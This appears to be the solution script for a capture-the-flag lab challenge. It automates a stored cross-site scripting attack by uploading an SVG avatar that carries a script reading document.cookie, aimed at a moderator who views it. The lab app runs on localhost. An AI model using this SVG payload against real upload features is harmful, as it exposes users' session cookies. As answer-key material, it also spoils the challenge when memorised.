#!/usr/bin/env node
// Challenge 9 - Avatar Bomb: upload an SVG avatar with a script. The SVG is served from the shop's
// own origin, so the script runs when a moderator opens it and can read their cm_secret cookie.
// Usage: node solutions/09-avatar-bomb.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  // Log in as a normal customer so we are allowed to upload an avatar.
  const login = await fetch(`${BASE}/login`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: 'bob', password: 'B0b-the-builder', next: '/' }),
  });
  const cookie = login.headers.getSetCookie().find((c) => c.startsWith('cm.sid=')).split(';')[0];

  // Upload an SVG avatar whose script shows document.cookie.
  const svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>';
  const fd = new FormData();
  fd.append('avatar', new Blob([svg], { type: 'image/svg+xml' }), 'avatar.svg');
  await fetch(`${BASE}/profile/avatar`, { method: 'POST', redirect: 'manual', headers: { Cookie: cookie }, body: fd });

  // The moderator has opened the avatar: the profile page shows what popped up in their browser.
  const profile = await (await fetch(`${BASE}/profile`, { headers: { Cookie: cookie } })).text();
  const flag = profile.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('the moderator saw no pop-up with the flag');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
